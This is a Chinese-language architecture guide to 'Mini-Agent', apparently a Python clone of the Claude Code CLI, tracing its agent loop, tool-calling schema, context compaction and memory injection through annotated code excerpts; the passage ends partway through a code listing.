
## 目录

1. [第一层：这个项目是什么？](#第一层这个项目是什么)
2. [第二层：整体架构图](#第二层整体架构图)
3. [第三层：核心模块详解（运行链追踪）](#第三层核心模块详解运行链追踪)
   - [1. Agent Loop — 用户输入 "帮我读 README.md"](#1-agent-loop--agent-主循环)
   - [2. Tool Calling — LLM 怎么知道该用 Edit 而不是 Write](#2-tool-calling--工具调用系统)
   - [3. Permission System — Bash "sudo apt install nginx" 完整链](#3-permission-system--权限系统)
   - [4. Prompt Builder — 启动时系统提示怎么拼出来](#4-prompt-builder--系统提示构建)
   - [5. Skill System — 触碰 .py 文件自动激活 code-review](#5-skill-system--技能插件系统)
   - [6. Memory — "帮我改 src/main.py" 记忆检索注入 + 时效标记](#6-memory--记忆系统)
   - [7. Context Compression — 30 轮对话触发 AutoCompact](#7-context-compression--上下文压缩)
   - [8. Session/Dream — 对话记录、恢复、崩溃修复、元数据](#8-session--会话管理)
   - [9. Background Tasks — 后台任务 + Autonomous Agent 自主任务发现 + Idle/Shutdown 状态机](#9-background-tasks--后台任务)
   - [10. Hook System — 27 个事件 + 4 种命令 + 异步/会话/Frontmatter 子系统](#10-hook-system--agent-生命周期的插件系统)
   - [11. Multi-Agent Collaboration — 团队创建 + 消息通信 + 子 Agent 生成](#11-multi-agent-collaboration--团队创建--消息通信--子-agent-生成)
   - [12. MCP Protocol — JSON-RPC 2.0 网关 + 工具代理 + 资源管理 + ToolSearch](#12-mcp-protocol--json-rpc-20-网关--工具代理--资源管理)
   - [13. Worktree Isolation — Git 工作区隔离 + 并行实验](#13-worktree-isolation--git-工作区隔离--并行实验)
   - [14. ClaudeMD Hierarchical Loading — 三层加载 + 条件规则延迟激活](#14-claudemd-hierarchical-loading--三层加载--条件规则延迟激活)
   - [15. Tool Reference — Read/Glob/Grep/Bash/PowerShell/TodoWrite/WebFetch/WebSearch/AskUserQuestion/PlanMode/NotebookEdit/Brief/TerminalCapture/VerifyPlan/Config](#15-tool-reference--独立工具速查)
   - [16. Failure Handling — 重试退避 + 轮次上限 + 空响应 + 参数校验 + 中断](#16-failure-handling--agent-崩不掉的五道闸-)
   - [17. 综合演示 — 一次跑通 8 个能力（真实输出）](#17-综合演示--一次跑通-8-个能力)
   - [18. 集成 Benchmark — 单元测试全绿为什么还是跑不通](#18-集成-benchmark--单元测试全绿为什么还是跑不通-)


---

## 第一层：这个项目是什么？

### 一句话定义

**Mini-Agent 是 Claude Code CLI 的 Python 复刻版** —— 一个可以用自然语言驱动、自主调用工具完成任务的 AI 编程助手。


### 术语约定

这三个词在文档里反复出现，先统一一下：

| 术语 | 含义 | 代码对应 |
|------|------|---------|
| **每轮** | 一次 LLM API 调用 | `_run_loop()` 的 `while True` 迭代一次 |
| **每次对话** | 一个用户输入 → Agent 完成回复 | `AgentLoop.run()` 一次完整的进入→返回 |
| **会话** | 程序从启动到退出的整个生命周期 | `main.py` 的整个进程 |

```
会话 = 程序启动到退出
  ├── 对话 1: "帮我读 README"
  │     ├── 第 1 轮: LLM → Read → 结果
  │     ├── 第 2 轮: LLM → "文件内容是..."
  │     └── 结束（无 tool_use，return）
  ├── 对话 2: "改一下端口号"
  │     ├── 第 1 轮: LLM → Read → 结果
  │     ├── 第 2 轮: LLM → Edit → 结果
  │     └── 第 3 轮: LLM → "改好了"
  └── /exit → 会话结束
```

---

## 第二层：整体架构图

```
┌─────────────────────────────────────────────────────────┐
│                      main.py（入口）                      │
│               build_everything() 组装所有组件              │
└────────────────────┬────────────────────────────────────┘
                     │
        ┌────────────┼────────────┐
        │            │            │
        ▼            ▼            ▼
┌───────────┐ ┌──────────┐ ┌──────────┐
│  Prompt   │ │  Agent   │ │  Tools   │
│  Builder  │ │  Loop    │ │  系统    │
│  系统提示  │ │  主循环   │ │  33 个工具 │
└─────┬─────┘ └────┬─────┘ └────┬─────┘
      │            │            │
      │   ┌────────┴────────┐   │
      │   │  上下文压缩系统  │   │
      │   │ Compact / Micro │   │
      │   └────────┬────────┘   │
      │            │            │
      ▼            ▼            ▼
┌─────────────────────────────────────────────────────────┐
│                      支撑系统                             │
│  Memory(记忆) │ Skills(技能) │ Tasks(后台任务) │ Session  │
│  Hooks(钩子)  │ CLAUDE.md   │ Transcript      │ DreamService │
└─────────────────────────────────────────────────────────┘
```

### 启动流程

```
main.py:build_everything(config)
  │
  ├── ClaudeMdLoader           ← 加载 CLAUDE.md 指令文件（从用户目录 + 项目目录）
  ├── DreamService             ← 自动记忆提取服务（存储记忆）
  ├── MemoryStore              ← 加载记忆（.md 文件兜底 + Milvus 向量检索）
  ├── SkillLoader              ← 加载 .claude/skills/*/SKILL.md
  ├── TaskStore + TaskRunner   ← 后台任务系统（启动后台子进程/子Agent）
  ├── TranscriptStore          ← 对话记录存储（JSONL 文件兜底 + Redis 双写）
  ├── SessionResume            ← 会话恢复管理器
  ├── ToolRegistry             ← 注册全部工具到一个字典里
  ├── Hook 系统加载             ← settings.json 分层加载（全局默认 + 项目合并）
  ├── PromptBuilder            ← 接收上面所有组件，准备动态构建系统提示
  └── AgentLoop                ← 接收配置和所有组件，启动主循环
```

**设计模式：依赖注入** — 所有组件在 `build_everything()` 中创建并注入，而不是在各自模块中硬编码依赖。这样做的好处是：测试时可以轻松替换任何一个组件。

---

## 第三层：核心模块详解（源码直链追踪）

> 每个模块用一条命令从头追到尾。不画抽象流程图——直接看代码在哪定义、在哪收集、在哪使用。

---

### 1. Agent Loop — "帮我读 README.md" ⭐⭐⭐⭐⭐

**第 1 步：`main.py` 收用户输入 → `loop.py` 启动 AgentLoop.run() → 内部 while True 循环 → LLM 返回 tool_use → 执行工具 → 结果回传 → 循环继续或结束**

所属文件：`agent/loop.py` — `AgentLoop.run()` → `_run_loop()` → `_call_llm()` → `_execute_tool()`

`main.py` 的 `run_interactive()` 创建 AgentLoop 后调 `run()`，内部 `_run_loop()` 是核心 while True：每轮先做 micro-compact + task poll + inbox poll，然后调 `_call_llm()` 发 API 请求。LLM 返回后解析 text/tool_use，有 tool_use 就执行，没 tool_use 就结束。

---

#### 第 1 步：main.py 等到用户打字，交给 AgentLoop

[main.py:323-365](main.py#L323-L365)：

```python
user_input = input("> ").strip()
async for chunk in loop.run(user_input):    # 把用户输入交给 AgentLoop
    print(chunk, end="", flush=True)        # 收到一段就打印一段——打字机效果
```

> `input()` 阻塞等待，直到用户按回车。然后 `loop.run()` 是一个异步生成器——LLM 每吐出一个字，就 yield 回来，main 立刻打印。用户看到字一个一个蹦出来。

---

#### 第 2 步：AgentLoop.run() — 准备运行环境和依赖

[agent/loop.py:105-168](agent/loop.py#L105-L168)：

```python
async def run(self, user_message, system_prompt=None,
              agent_name="main", autonomous=False):
    self._abort_signal.clear()                    # 上一轮的中断不影响这一轮
    context = ToolUseContext(                     # 工具执行时需要的环境信息
        working_dir=self.config.working_dir,      # 当前工作目录——所有相对路径的基准
        abort_signal=self._abort_signal,          # Ctrl+C 取消信号（见第 16 章）
    )
    context.messages = [{"role":"user", "content": user_message}]

    sp = self.prompt_builder.build(user_message)  # 拼系统提示（见 Prompt Builder 模块）
    tools = self.tool_registry.get_tool_schemas()  # 33 个工具的 name+description+schema

    async for chunk in self._run_loop(state, sp, tools, autonomous):
        yield chunk       # ← 把 _run_loop 的输出传给 main.py
```

> `agent_name` 用于把这个 loop 注册进 mailbox（子 Agent 之间能互发消息，见第 11 章）；`autonomous=True` 时无工具调用不退出，改为进 IDLE 轮询任务队列（见第 9 章）。

> 这里做的事情就叫"依赖注入的产物"——AgentLoop 在构建时已经拿到了所有组件（ToolRegistry、PromptBuilder、PermissionContext...），run() 只是把它们用起来。

---

#### 第 3 步：_run_loop() — 每轮的步骤（每轮 = 一次 LLM API 调用）

[agent/loop.py:180-506](agent/loop.py#L180-L506)：

```python
async def _run_loop(self, state, system_prompt, tools):
    while True:          # ← 靠 return 退出。什么时候 return？LLM 不再调工具时

        # ━━━━ 第 1 轮（共 N 轮，N 取决于 LLM 调了几次工具）━━━━

        # 步骤 1: TaskPoller 轮询 [line 162]
        self.task_poller.poll_and_inject(context.messages)
```

> 检查所有后台任务状态。有刚完成的任务，就把完成通知作为**普通 user 文本消息**注入消息列表：
>
> ```
> [Background Task a_ew84iv3x completed successfully, exit code 0, took 4.4s]
>   Description: 统计 README
>   Use TaskOutput(task_id='a_ew84iv3x') to read the full output.
> ```
>
> 注意不能用 tool_result —— 后台任务的完成是个异步事件，不对应任何一次工具调用，`tool_use_id` 填什么都会让下一次 API 400（详见第 9 章）。没有后台任务时跳过，零成本。

```python
        # 步骤 2: tool_result_budget [line 168]
        context.messages = self._apply_tool_result_budget(context.messages)
```

> 单个工具结果超过 5 万字符时，把内容写到临时文件里，消息列表里只留文件路径和预览。
> 防止某一次 Read 返回了一个 10 万行的文件把上下文撑爆。
> 第 1 轮还没有工具结果，跳过。

```python
        # 步骤 3: MicroCompact [line 171]
        context.messages = self.micro_compact.compact(context.messages)
```

> 免费的上下文清理。遍历消息列表，找到 type="tool_result" 的块，不在**最近 5 个**之内的，把 content 替换为 `"[Old tool result content cleared]"`（`MicroCompact(keep_recent=5)`，[agent/loop.py:80](agent/loop.py#L80)）。
> 5000 字符变 35 字符。LLM 还能看到"我调用过这个工具"，但看不到具体内容了——需要的话可以重新读，原始文件还在磁盘上。
> 不调 LLM，纯字符串操作，零成本。

```python
        # 步骤 4: AutoCompact [line 174]
        context = await self.compact_manager.check_and_compact(context, ...)
```

> 检查是否真的快满了。估算 token 数，和阈值 144K 比较。估算按字符类分开算——CJK ≈ 1.5 字符/token，其余 ≈ 4 字符/token（实测 1000 中文字 ≈ 666 token，1000 英文字符 ≈ 250 token）。
> 超过阈值 → 调用 LLM 把早期对话（保留最后 2 组）完整轮次总结成一段摘要。付费操作，不轻易触发；失败时保持上下文原样不动（见第 7 章）。

```python
        # 步骤 5: 记忆检索 [line 184]
        await self._inject_memories(context.messages, turn)
```

> 每轮根据最新用户消息检索相关记忆，注入为 system-reminder。第 1 轮可能 1-3 条，后面几轮 already_surfaced 过滤后通常没有新的。

```python
        # 步骤 6: 消息规范化 [line 191]
        context.messages = self._normalize_messages(context.messages)
```

> 在发给 LLM 之前清理消息列表：合并连续的同角色 user 消息（因为工具结果也是 user 角色）、过滤掉 content 为空的 assistant 消息（API 不接受）、过滤 thinking 块（DeepSeek 的草稿纸，下一轮不需要也不能传）。
>
> 为什么工具结果是 user 角色？Anthropic API 只认 user 和 assistant 两个角色。从 LLM 视角看，工具结果和用户说的话都是"外部来的信息"，统一归为 user。

```python
        # 步骤 7: 调用 LLM [line 193]
        response = await self._call_llm(system_prompt, context.messages, tools)
```

[agent/loop.py:665-695](agent/loop.py#L665-L695) — `_call_llm()` 内部：

```python
async def _call_llm(self, system_prompt, messages, tools):
    return await with_retry(          # ← 网络抖动/429/5xx 自动退避重试
        lambda: self.client.messages.create(
            model=self.config.model_id,
            max_tokens=8000,         # LLM 最多回复 8000 token
            system=system_prompt,    # 系统提示（~3000-5000 字符，由 PromptBuilder 拼出）
            messages=messages,       # 对话历史（用户说的话 + 之前工具执行的结果）
            tools=tools,             # 33 个工具的 name+description+input_schema
        ),
        on_retry=_note,
    )
```

> 一次 API 调用，三样东西一起发给 LLM。system 是一次性的告诉 LLM"你的角色和规则"，messages 是当前对话的所有上下文，tools 是 LLM 可以调用的所有工具列表。
>
> 注意传给 `with_retry` 的是 `lambda` 而不是 coroutine —— Python 的 coroutine 只能 await 一次，直接传结果第二次重试会报 `cannot reuse already awaited coroutine`。重试策略见第 16 章。

```python
        # 步骤 8: 解析 LLM 回复 [line 199]
        for block in response.content:
            if block.type == "text":               # 文本 → 输出给用户看
                yield block.text
            elif block.type == "tool_use":          # 工具调用 → 收集起来稍后执行
                tool_uses.append(block)
```

> LLM 的一个回复里可以同时包含多个 block——一段文字解释 + 一个 Read 调用 + 一个 Grep 调用，全在一个 response 里。text 块直接展示给用户，tool_use 块收集起来批量执行。

```python
        # 把 assistant 消息加入对话历史
        context.messages.append({
            "role": "assistant",
            "content": [block for block in response.content
                        if block.type != "thinking"]  # thinking 是草稿纸，排除
        })
```

> 为什么要排除 thinking？thinking 块是 DeepSeek 特有的"内心独白"（"用户要读文件，我应该用 Read 工具..."），带有签名校验。对话一旦被修改（加工具结果），签名失效，下次传回去会报 API 错误。

```python
        # 步骤 9: 检查是否结束 [line 230]
        if not tool_uses:
            return    # ← 退出 while True，循环结束，任务完成
```

> LLM 只返回了文本没有调任何工具 → 任务完成。

```python
        # 步骤 10: 分区执行 [line 237]
        batches = self._partition_tool_calls(tool_uses)
```

[agent/loop.py:581-609](agent/loop.py#L581-L609) — `_partition_tool_calls()` 内部：

```python
def _partition_tool_calls(self, tool_uses):
    for tu in tool_uses:
        tool = self.tool_registry.get(tu.name)
        is_safe = tool.is_concurrency_safe(input_data)
        if is_safe and batches and batches[-1]["is_concurrency_safe"]:
            batches[-1]["blocks"].append(tu)    # 追加到当前并行 batch
        else:
            batches.append({"is_concurrency_safe": is_safe, "blocks": [tu]})
    return batches
```

> 如果 LLM 同时要求 Read(a.py) + Read(b.py) + Write(c.py)：
> - 前两个 Read 都是 `concurrency_safe=True`，合并到一个 batch，用 `asyncio.gather` 同时执行
> - Write 是 `concurrency_safe=False`，单独一个 batch，等前面跑完再执行
> - 节约时间：两个 Read 并行，总耗时 = 慢的那个，而不是两个相加

```python
        # 步骤 11: 执行工具 [line 243]
        tool, result = await self._execute_tool(tool_use, context)
```

[agent/loop.py:699-775](agent/loop.py#L699-L775) — `_execute_tool()` 内部：

```python
async def _execute_tool(self, tool_use, context):
    tool = self.tool_registry.get(tool_use.name)    # 按名字从注册表找工具实例

    input_data = tool_use.input                      # LLM 给的参数（做什么）

    # 权限检查（见权限系统模块）
    if self.permission_context:
        permission_result = await self._check_permission(tool_name, input_data)
        if permission_result.behavior == "deny":
            return (tool, ToolResult(is_error=True, content="Permission denied"))
```

> `tool_use.input` 来自 LLM，比如 Read 的 `{"file_path":"README.md"}`。
> 它和 `context`（Agent Loop 给的运行环境）是分开的两个参数。

```python
    result = await tool.call(input_data, context)    # 真正执行
    return (tool, result)
```

```python
        # 步骤 12: 工具结果追加到消息列表 [line 278]
        context.messages.append({
            "role": "user",                          # ← 工具结果是 user 角色！
            "content": [tool.map_result_to_block_param(result, tool_use.id)]
        })
```

```python
        # 步骤 13: 条件规则和技能发现 [line 287]
        touched_files = self._collect_touched_files(tool_uses)
        if self.claude_md_loader:
            self.claude_md_loader.activate_rules_for_paths(touched_files)
        if self.skill_loader:
            self.skill_loader.activate_conditional_for_paths(touched_files, cwd)
```

> 每次工具执行后，检查触碰了什么文件。如果 CLAUDE.md 或 Skill 有匹配的条件规则（`paths: ["*.py"]`），激活它们。下次 LLM 调用时，系统提示里就会包含新激活的规则或技能指令。条件规则不是启动时就注入的，是"碰到了才激活"。 如果不碰 .py 文件，LLM 永远不看到这条规则，省 token。碰了，规则立刻激活，后续轮次生效
> 为什么不llm返回edit某个py，但是还没有调用edit，在这个时候激活？因为条件规则注入的是系统提示，影响的是 LLM 行为，不影响工具执行。llm返回{"type": "tool_use", "name": "Edit", "input": {"file_path": "foo.py", "old_string": "x=1", "new_string": "x=2"}} Edit 工具只是机械地执行字符串替换



#### 循环的本质：Agentic Search — 为什么不需要 RAG？

回头看这个 `while True` 循环，它不只是"执行工具"的流水线。它本身就是 **Agentic Search（智能搜索）** 的引擎：

```
用户问："config 里那个超时参数在哪定义的？"

第 1 轮：LLM 调 Grep(pattern="timeout")           → 返回 80 条结果，太多
第 2 轮：LLM 思考 → 改写 Grep(pattern="timeout.*config")  → 15 条
第 3 轮：LLM 再思考 → Grep(pattern="timeout_ms|TIMEOUT")  → 3 条
第 4 轮：LLM 读其中 1 个文件 → 找到答案，return 文本给用户
```

**不是 Grep 聪明，是循环聪明。**

- Grep 只是纯字符串匹配（Python `re` 逐行扫），零智能
- 但 LLM 在每一轮都能**看到上一轮的搜索结果**，像人一样："不对，范围太宽了，我换个关键词试试"
- 这个"搜索 → 观察 → 改写查询 → 再搜索"的闭环，就是 Agentic Search
- **它不需要 Embedding、不需要向量数据库、不需要 RAG pipeline**——`while True` 循环本身就是检索机制

对比传统 RAG：

| | RAG | Agentic Search（本项目的做法） |
|---|---|---|
| **基础设施** | embedding 模型 + 向量数据库 | 零——只有 `while True` + Grep |
| **检索方式** | 一次性语义匹配 | 多轮迭代，逐步逼近 |
| **改写 Query** | 需要额外的 Query Rewriter 模块 | **不需要**——LLM 看到结果后自然就会改写 |
| **精度** | 取决于 embedding 质量和 top-K | 取决于 LLM 能迭代多少轮 |
| **能否达到/超过 RAG** | — | ✅ 模型不断改写查询，效果可达到甚至超过传统 Embedding 检索 |

> **这就是 Claude Code 不用 RAG 的原因。** Claude Code 用的也是同一套：Agent + Grep/ripgrep，靠模型在循环里不断改写查询，而不是靠 embedding 一次匹配。你的 mini-agent 用 `while True` + Python `re`，原理完全一致。

---


#### 整条链回顾

```
╔══════════════════════════════════════════════════════════════════╗
║                      Loop 前 —— 启动 & 准备                      ║
╚══════════════════════════════════════════════════════════════════╝

main.py: build_everything() —— 按 AgentLoop 参数顺序逐层创建
  │
  │  依赖规则: 被依赖的先创建，消费者后创建。PromptBuilder 依赖其他组件，
  │  所以它虽然在 AgentLoop 参数里排中间，但创建时机最晚。
  │
  ├── 💿 启动配置 ──────────────────────────────────────────
  │   └── 加载 .env → Config（API key、模型名、base URL）
  │
  ├── 🔧 运行时 ────────────────────────────────────────────
  │   ├── ToolRegistry.register_all([Read, Edit, Write, Bash, ...共 33 个])
  │   └── TaskStore + TaskRunner + TaskPoller → 后台任务系统就绪
  │
  ├── 📝 注入文本（数据源，依赖简单，先创建）─────────────────
  │   ├── ClaudeMdLoader.load_all() → 层级加载 CLAUDE.md
  │   │     User(~/.claude/) → Project(根→CWD每层) → Local(CLAUDE.local.md)
  │   ├── SkillLoader.load_all() → 扫描 .claude/skills/*/SKILL.md
  │   │     ├── 无条件技能 → 注入系统提示
  │   │     └── 条件技能（有 paths） → 放入"待激活区"
  │   └── MemoryStore → 读 memory/ 下所有 .md 文件 + Milvus 向量检索
  │        记忆双写：文件（.md + MEMORY.md）兜底 + Milvus 向量（BGE-M3 稠密 + BM25 稀疏）
  │
  ├── 💾 持久化 ────────────────────────────────────────────
  │   ├── TranscriptStore → 对话内容双写存储 (JSONL + Redis)
  │   │     <project>/7d29a1e1e853.jsonl ← 每条消息逐行追加（文件兜底）
  │   │     Redis session:{sid}:messages ← 同上内容（读优先 Redis，降级文件）
  │   │     <project>/7d29a1e1e853/subagents/ ← 子 Agent 转录
  │   ├── SessionMetadata → sessions/index.json
  │   │     存会话的"目录卡片"（title/work_dir/时间戳），不存对话内容
  │   ├── SessionResume → 依赖 TranscriptStore，读 Redis 优先恢复对话（降级 JSONL）
  │   └── DreamService  → 跨会话整理记忆（依赖 TranscriptStore）
  │
  ├── 📝 注入文本（消费者，依赖上面的组件，最后创建）─────────
  │   └── PromptBuilder(tool_registry, skill_loader, memory_store,
  │                      claude_md_loader, session_resume)
  │        5 个构造参数 = 数据源，build() 时才拼成 13 段文本:
  │          tool_registry  ──→ ②(环境信息) + ⑥(技能引导)
  │          skill_loader   ──→ ⑥(技能引导)
  │          memory_store   ──→ ⑦(记忆索引 MEMORY.md)
  │          claude_md_loader ─→ 条件: CLAUDE.md 内容 insert(0)
  │          session_resume ──→ 条件: Session 摘要 append
  │        其余 ①③④⑤⑧⑨⑩⑪⑫⑬ 是硬编码文本
  │
  ├── 🔒 运行时拦截 ────────────────────────────────────────
  │   ├── PermissionContext → settings.json 分层加载权限规则
  │   │     全局默认（mini-agent/settings.json）+ 项目覆盖合并
  │   └── Hook 配置 → settings.json 分层加载所有 hook 事件
  │         同上：全局默认 hook + 项目 hook 合并
  │
  └── 组装: AgentLoop 按角色分组的参数顺序注入 ──────────────
        │
        AgentLoop(
          # 💿 启动配置
          config,
          # 🔧 运行时引擎
          tool_registry,      # _execute_tool() 时按名字取工具实例执行
          task_poller,        # 每轮注入后台任务/子 Agent 的完成通知
          # 📝 注入文本
          prompt_builder,
          claude_md_loader,   # 触碰 .py 时激活条件规则
          skill_loader,       # 触碰 .py 时激活条件技能
          # 🔒 运行时拦截
          permission_context,
          hook_configs,
          # 💾 持久化
          transcript_store,
          session_metadata,
        )
        │
        │  📝 注入文本 = 影响 LLM 看到的系统提示/消息内容
        │  🔧 运行时   = 在 Agent Loop 运行期间被调用，控制行为
        │  🔒 运行时拦截 = 工具执行前拦截（权限）或事件触发（hook）
        │  💾 持久化   = 写磁盘（JSONL 兜底）+ 云（Redis/Milvus）
        │  💿 启动配置 = 一次性配置，不参与运行时循环
        │
main.py: DreamService.should_run()? → 过三道门 → fork 子Agent 整理记忆
  │
  ├── 24h 时间门 ✓  →  5 sessions 门 ✓  →  无并发锁 ✓  →  run_dream()
  │     (不通过则跳过，零成本)
  │
  ▼
main.py: while True:  ← 等待用户输入的循环（每次迭代 = 一次对话，不是一个 LLM 调用）
  │
  ├── input("> ") → 阻塞等待用户输入
  │
  ▼
AgentLoop.run(user_input):
  │
  ├── self._abort_signal.clear() —— 上轮中断不影响这轮
  ├── 创建 ToolUseContext（working_dir、abort_signal）
  │     abort_signal 建在 loop 上而非每次新建，
  │     外部 Ctrl+C 处理器才拿得到句柄
  ├── PromptBuilder.build(user_input) → 组装系统提示 (~18KB)
  │     静态7段 + 动态13段（见下）+ CLAUDE.md + Session摘要
  │     ┌─────────────────────────────────────────────┐
  │     │ 动态13段（始终存在的 base list）:              │
  │     │   ① 工具结果提醒                              │
  │     │   ② 环境信息（工作目录、平台、模型名）          │
  │     │   ③ 系统提醒（<system-reminder> 标签说明）     │
  │     │   ④ Hook 说明                                │
  │     │   ⑤ 语言适配（用户用什么语言就回什么）          │
  │     │   ⑥ 技能引导（可用 /code-review 等）           │
  │     │   ⑦ 记忆索引 + 使用说明（MEMORY.md 全文）      │
  │     │   ⑧ MCP 工具约定                              │
  │     │   ⑨ Agent 协作（TeamCreate/SendMessage）      │
  │     │   ⑩ Worktree 隔离                             │
  │     │   ⑪ ToolSearch 发现                           │
  │     │   ⑫ VerifyPlanExecution 验证                  │
  │     │   ⑬ TerminalCapture 终端捕获                  │
  │     │                                              │
  │     │ 条件追加（有就放，没有就跳）:                   │
  │     │   + CLAUDE.md 内容 → insert(0) 插到最前面      │
  │     │   + Session 摘要  → append 末尾               │
  │     │   + extra_context → append 末尾               │
  │     └─────────────────────────────────────────────┘
  ├── ToolRegistry.get_tool_schemas() → 33 个工具的 name+desc+schema
  ├── TranscriptStore 记录 session 元数据 + 保存用户消息
  └── 进入 _run_loop()

╔══════════════════════════════════════════════════════════════════╗
║                      Loop 中 —— 主循环                           ║
╚══════════════════════════════════════════════════════════════════╝

_run_loop() while True:
  │
  ├─────────────────── 第 1 轮 ───────────────────┤
  │                                               │
  ├── ⓪ 闸门（轮次最顶端，见第 16 章）              │
  │     ├ abort_signal.is_set()? → [Aborted] 退出  │
  │     └ turn > max_turns(50)?  → 停止             │
  ├── ① 消息轮询 —— 三个来源合并注入                │
  │     ├ TaskPoller: 后台任务/子 Agent 完成通知    │
  │     │   （普通 user 文本，不是 tool_result）    │
  │     ├ mailbox: 队友消息 / shutdown 协议         │
  │     └ 异步 hook 回执                            │
  ├── ② tool_result_budget（第1轮无工具结果，跳过） │
  ├── ③ MicroCompact（第1轮无工具结果，跳过）        │
  ├── ④ AutoCompact 检查（token 远未超阈值，跳过）   │
  │     失败时 passthrough 保原样，连续 3 次熔断     │
  ├── ⑤ 记忆检索（向量优先，Milvus 不可用降级 LLM   │
  │     直选；命中的记忆打 usage 点）                │
  ├── ⑥ 消息规范化（合并连续user、过滤空assistant、  │
  │     过滤 thinking 块）                          │
  ├── ⑦ 调用 LLM（system + messages + tools）       │
  │     with_retry 包裹: 网络/429/5xx 退避重试      │
  │     重试耗尽 → [API call failed] 优雅退出       │
  ├── ⑧ 解析: text(yield给main展示) + tool_use(收集) │
  │     两者皆空 → 空响应，注入提示重试，3 次报错    │
  ├── ⑨ 检查是否结束 → 有 tool_use，继续            │
  ├── ⑩ 分区工具调用（Read 并行batch，Write 单独）   │
  │     并行用 gather(return_exceptions=True)       │
  ├── ⑪ execute_tool() 四道关卡:                    │
  │     参数校验(jsonschema) → PreToolUse Hook      │
  │       → 权限检查 → tool.call()                  │
  │     任何一道拦下 → is_error 结果回填模型         │
  ├── ⑫ 工具结果追加到 messages（role: "user"）      │
  ├── ⑬ 条件规则/技能发现（触碰 .py？激活对应规则）  │
  │                                               │
  ├─────────────────── 第 2 轮 ───────────────────┤
  │                                               │
  ├── ⓪ 闸门（未中断，turn=2 < 50，放行）           │
  ├── ① 消息轮询                                    │
  ├── ② tool_result_budget（结果不超5万字，跳过）    │
  ├── ③ MicroCompact（仅1个结果，保留最近5个，跳过） │
  ├── ④ AutoCompact 检查                            │
  ├── ⑤ 记忆检索（already_surfaced 过滤，无新的跳过）│
  ├── ⑥ 消息规范化                                  │
  ├── ⑦ 调用 LLM（消息里包含了上一轮的文件内容 +     │
  │     新激活的条件规则）                           │
  ├── ⑧ 解析: 有 text，没有 tool_use                 │
  └── ⑨ 检查是否结束 → 无 tool_use 且有文本          │
        → return 退出（若文本也为空则算空响应）      │
                                                  │
╔══════════════════════════════════════════════════╗
║                    Loop 后                        ║
╚══════════════════════════════════════════════════╝

_run_loop() return → AgentLoop.run() 结束 → async for 退出
  │
  ▼
main.py: 收到最终文本 → print() → 用户看到结果
  │
  ├── 对话结束，TranscriptStore 已保存完整对话记录
  │    （每次 assistant 回复 + 工具结果后都实时双写：JSONL + Redis）
  │
  ├── MemoryExtractor: 启动子 Agent 分析刚结束的对话
  │    → 有值得记住的新信息？
  │    → 写新 .md 到 memory/ → 更新 MEMORY.md 索引
  │    → 同步记忆到 Milvus（提取后 sync_to_milvus，向量检索用）
  │       写入前算内容签名比对，换个名字重写一遍的
  │       重复记忆会被跳过（见第 6 章）
  │    → 没有则跳过
  │
  └── 回到 while True 顶部 → input() 等待下一条用户输入
       │
       ├── 用户输入新问题 → 再次进入 AgentLoop.run()
       ├── 运行期间 Ctrl+C → request_abort() → 下一轮边界处
       │    优雅退出（转录完整，可 /resume 续跑）
       └── 提示符处 /exit 或 Ctrl+C → 程序退出
```

> **关键点：**
> - **Loop 前**所有组件创建一次，整个程序生命周期复用——不是每次对话都重建
> - **Loop 中** `while True` 靠 `return` 退出，不是靠条件判断
> - **Loop 后** MemoryExtractor 是每次对话都跑（轻量），DreamService 是启动时跑一次（重量，有过门条件）
> - Transcript 保存在 Loop 中的 ⑦⑫ 步骤实时追加，不受 compact 影响——compact 只缩内存中的 messages，不动磁盘上的 JSONL
> - **Agentic Search**：`while True` 让 LLM 可以"搜索 → 看结果 → 改写查询 → 再搜索"，不需要 RAG 或向量数据库
### 2. Tool Calling — "把 src/main.py 的 PORT 从 3000 改成 8080" ⭐⭐⭐⭐⭐

**第 2 步：`edit_tool.py` 定义 EditTool → `main.py` 注册到 ToolRegistry → `registry.py` 转 schema → `loop.py` 发给 LLM → LLM 返回 tool_use → `_execute_tool()` 执行 → 结果注入 messages**

所属文件：`tools/edit_tool.py` — `EditTool.call()` → `ToolResult.to_block_param()`
        `tools/registry.py` — `ToolRegistry.get_tool_schemas()`
        `agent/loop.py` — `_execute_tool()` → `tool.call()`

`ToolRegistry.get_tool_schemas()` 把 Tool 对象的 name/description/input_schema 转成 Anthropic API 格式的 tools 参数。LLM 返回 tool_use block 后，`_execute_tool()` 从 registry 取出 Tool 实例，调 `tool.call(input_data, context)` 执行，结果通过 `map_result_to_block_param()` 序列化为 tool_result 注入 messages。

> 本章用的是第 17 章综合演示里的真实场景：演示项目 `src/main.py` 内容是
> ```python
> PORT = 3000
> API_KEY = "sk-test-broken"
> ```
> 给 Agent 的话是「读取 src/main.py，把 PORT 从 3000 改成 8080。只改这一处。」
> 真实跑出来的工具轨迹是 `Executing: Read → Executing: Edit`，耗时 42.0s。

---

#### 第 1 步：edit_tool.py 里定义工具的"名片"

[tools/edit_tool.py:9-37](tools/edit_tool.py#L9-L37)：

```python
class EditTool(Tool):
    name = "Edit"
    description = "Perform exact string replacement in a file..."
```

> `name` 和 `description` 是给 LLM 看的。LLM 通过这行文字理解"这个工具能干什么"。
> 如果 description 写错了（比如写成了 "Creates new files"），LLM 就永远不会选它来修改文件。
> description 就是 LLM 选择工具的唯一依据。

```python
    def input_schema(self):
        return {
            "type": "object",
            "properties": {
                "file_path":  {"type": "string", "description": "要修改的文件"},
                "old_string": {"type": "string", "description": "要被替换的文本（必须唯一匹配）"},
                "new_string": {"type": "string", "description": "替换成什么"},
                "replace_all": {"type": "boolean", "default": False,
                                "description": "替换全部出现处，而不是要求唯一匹配"},
            },
            "required": ["file_path", "old_string", "new_string"],
        }
```

> `input_schema` 告诉 LLM 传参的格式。`"type":"object"` 表示传一个对象，`"properties"` 列了四个字段，`"required"` 里的三个必须填，`replace_all` 可选。
>
> schema 不只是给 LLM 看的说明书，也是**执行前的校验依据**——`_validate_tool_input()` 会拿它做 jsonschema 全量校验，类型不对、超出 `minimum/maximum` 的参数在工具执行前就被拦下（见第 16 章）。
> 这就是 JSON Schema——用 JSON 写的函数签名，相当于 Python 的 `def edit(file_path: str, old_string: str, new_string: str)`，但是给 LLM 看的。

```python
    async def call(self, input_data, context):
        # 实际执行：读文件 → 找 old_string → 替换 → 写回
        ...
```

> `call()` 是真正干活的代码。LLM 只负责选工具和给参数，不负责执行——执行是 Agent Loop 调 `call()` 来做的。

---

#### 第 2 步：main.py 把 33 个工具实例收集到一个注册表

[main.py:117-152](main.py#L117-L152)：

```python
registry = ToolRegistry()
registry.register_all([
    EditTool(),      # ← 实例对象，自带 name/description/input_schema/call
    ReadTool(),
